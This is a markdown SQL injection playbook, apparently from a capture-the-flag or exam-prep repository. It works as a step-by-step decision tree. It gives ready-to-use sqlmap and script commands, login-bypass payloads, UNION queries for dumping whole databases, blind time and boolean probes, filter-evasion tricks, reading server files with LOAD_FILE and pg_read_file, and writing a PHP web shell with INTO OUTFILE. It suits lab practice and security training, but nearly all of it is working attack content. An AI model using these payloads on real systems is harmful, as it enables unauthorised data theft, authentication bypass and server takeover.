# Path: SQL injection

Use when: search, filter, sort, numeric id, login, "report by name" — anything backed by a DB. CWE-89.
Big picture: [06-sqli/README](../06-sqli/README.md). Each step's output is the input of the next.

## 1. Which input breaks? (test **every** one: query, form, path segment `/photo/1`, cookie, JSON, header)
```bash
python scripts/sqli/sqli_probe.py "$T/search?q=FUZZ"                       # GET
python scripts/sqli/sqli_probe.py $T/login --data "username=FUZZ&password=x" # POST
python scripts/sqli/sqli_probe.py "$T/photo/FUZZ" --base 1                  # numeric path
sqlmap -u "$T/search?q=a" --batch                                          # standard tool (same 3 cases:
sqlmap -u "$T/login" --data "username=a&password=x" -p username --batch    #  GET, POST, path with *)
sqlmap -u "$T/photo/1*" --batch
```
By hand: baseline `bolt` → break `bolt'` → repair `bolt''`. Numeric: `1` vs `2-1` vs `1'`.

| You see | Means | Go |
|---|---|---|
| `'` → 500 / SQL error, `''` → normal again | string context, injectable | §2 (login) or §3 |
| `2-1` == `1` | numeric context (no quotes needed) | §3 |
| `'` and `''` **both** break | input validation, not SQL | other input / `"` / `\` |
| nothing changes at all | maybe blind | `x' AND SLEEP(3)-- -` / `x' AND 1=randomblob(300000000)--` (SQLite) slower? → §4 time; no → not this input |
| `'` → "blocked"/403 | WAF/filter | §8 |
| the input is a **table/column name** (`/report/<table>`, `?sort=`) | identifier injection | first ask for a table the UI never shows (`/report/vault`, `secret`, `flag`), then read where the export lands (`/reports/vault.csv`) → [file-read-write](../06-sqli/file-read-write.md) (sqli8); `?sort=` → `(CASE WHEN 1=1 THEN name ELSE price END)` boolean |

## 2. It's a login form
| Username | You see | Go |
|---|---|---|
| `admin'-- -` (any pw) | in | done → look for the flag on every page (sqli1) |
| `' OR 1=1-- -` | in as the first user | wrong user? `' OR 1=1 LIMIT 1 OFFSET 1-- -` … |
| `admin'#`, `') OR ('1'='1`, `" OR ""="` | in | query had `#`-only comments / parentheses / double quotes |
| "Bad password." for `zzz' OR '1'='1` | hash checked in code | forge the row: `zzz' UNION SELECT 1,'admin','<md5 of pw>','admin'-- -` + password `pw` (mt3) |
| still "invalid" on all | — | blind (§4) on the username, or the login isn't the SQL spot: test search/ids |
Detail: [auth-bypass](../06-sqli/auth-bypass.md)

## 3. Which DB? (one probe)
| Error text / probe that works | DB → syntax in [dbms-cheatsheet](../06-sqli/dbms-cheatsheet.md) |
|---|---|
| `You have an error in your SQL syntax`, `MariaDB`, `@@version` works | MySQL/MariaDB (`-- -`, `#`, `information_schema`) |
| `sqlite3.OperationalError`, `unrecognized token`, `sqlite_version()` works | SQLite (`sqlite_master`, no `information_schema`) |
| `pg_`, `invalid input syntax for type`, `version()` → PostgreSQL | Postgres |
| `Unclosed quotation mark`, `@@version` → Microsoft | MSSQL |
| no error text | try `' AND sqlite_version()>0-- ` / `' AND @@version>0-- -` / `' AND version()>''--` with §4 boolean |

## 4. How does data come back to you? → pick ONE (fastest first)
| What you observe | Technique | Next step |
|---|---|---|
| query **rows printed** (list, table, detail) | UNION | §5 |
| **DB error text** printed | error-based | `python scripts/sqli/error_extract.py "$T/search?q={}" --prefix "%' AND " --query "SELECT …"`, or `sqlmap -u "$T/search?q=a" -p q --technique=E --batch --dump` → [error-based](../06-sqli/error-based.md) (sqli2) |
| only true/false differ (count, "found", a row, length) | boolean blind | `blind_bool.py --template "zzz' OR ({cond})-- " --true-regex …`, or `sqlmap … --technique=B --string '<true text>' --dump` → [boolean-blind](../06-sqli/boolean-blind.md) (sqli4, sqli5) |
| same page, `SLEEP(2)` is 2 s slower | time blind | `blind_time.py`, or `sqlmap … --technique=T --dump` → [time-blind](../06-sqli/time-blind.md) |
| input is **saved** (guestbook, signup, comment) | INSERT/UPDATE | shape it: `x', (SELECT …))-- ` → [insert-update](../06-sqli/insert-update.md) (sqli6: time) |
| the app **uses** a value from the row (fetches a URL, sends mail) | out-of-band | UNION a URL you control → [out-of-band](../06-sqli/out-of-band.md) (sqli7) |

## 5. UNION, step by step
| Step | Send | You see → next |
|---|---|---|
| a. close the original | `zzz' ` (string, inside `LIKE` too) or `0 ` / `-1 ` (numeric) | no rows → good, your row will be alone |
| b. count columns | `zzz' ORDER BY 1-- -`, `2`, `3`… | first error at N+1 → **N columns** (or `UNION SELECT NULL,NULL…` until no error) |
| c. visible columns | `zzz' UNION SELECT 'c1','c2','c3','c4'-- -` | which `cN` shows on the page → put data there. Type error? use `NULL` + one string |
| d. tables | MySQL `GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()` · SQLite `group_concat(name) FROM sqlite_master WHERE type='table'` | table names → e |
| e. columns | MySQL `…columns WHERE table_name='vault'` · SQLite `sql FROM sqlite_master WHERE name='vault'` | column names → f |
| f. rows | `GROUP_CONCAT(CONCAT_WS('~',col1,col2) SEPARATOR ' ;; ') FROM vault` | data → `flag{`? |
Automate all of it: `python scripts/sqli/union_dump.py "$T/search?q={}" --prefix "zzz'" --comment "-- -" --dbms mysql --dump-all`,
or `sqlmap -u "$T/search?q=a" -p q --technique=U --batch --dump-all --exclude-sysdbs`
Detail: [union-based](../06-sqli/union-based.md) (sqli3, mt3)

## 6. Dump **everything** (where the exam was lost)
Every table, every column, every row, every schema (`information_schema.schemata`). Long output cut
at 1024 chars → `LIMIT n,1` or the script. Flag words: `vault`, `secret`, `flag`, `config`, `notes`, admin rows.

## 7. Data dumped, no flag
| You have | Go |
|---|---|
| password hashes / plaintext | crack → log in as that user/role → [auth-escalate §7](auth-escalate.md#7-role-pages-still-empty) ([next.md](next.md#a-hash)) |
| a `role` column, role-gated pages | forge a login row with that role (§2) |
| MySQL with FILE privilege | `UNION SELECT LOAD_FILE('/flag/flag')`; write a shell `INTO OUTFILE '/var/www/html/x.php'` → [file-read-write](../06-sqli/file-read-write.md) |
| Postgres superuser | `pg_read_file('/flag/flag')`, `COPY … TO PROGRAM` |
| other DBs/schemas listed | repeat §5 d–f with `table_schema='<other>'` |
→ [next.md](next.md)

## 8. Something filters you
| Blocked | Use |
|---|---|
| spaces | `/**/`, `%09`, `%0a`, `()` around expressions |
| `UNION`/`SELECT` keywords | `UnIoN`, `UNI/**/ON`, `UNIunionON` (strip-once) |
| `'` | numeric context, `0x61646d696e` hex strings, `CHAR(97,…)` |
| comments `--`/`#` | close it yourself: `' OR '1'='1` / `…UNION SELECT 1,2,'3` |
| `=` | `LIKE`, `IN ()`, `BETWEEN` |
More: [dbms-cheatsheet §Filter evasion](../06-sqli/dbms-cheatsheet.md#filter-evasion). Stuck 15 min → [sqlmap](../tools/sqlmap.md) with `--level 5 --risk 3 --tamper=space2comment` on the same request.
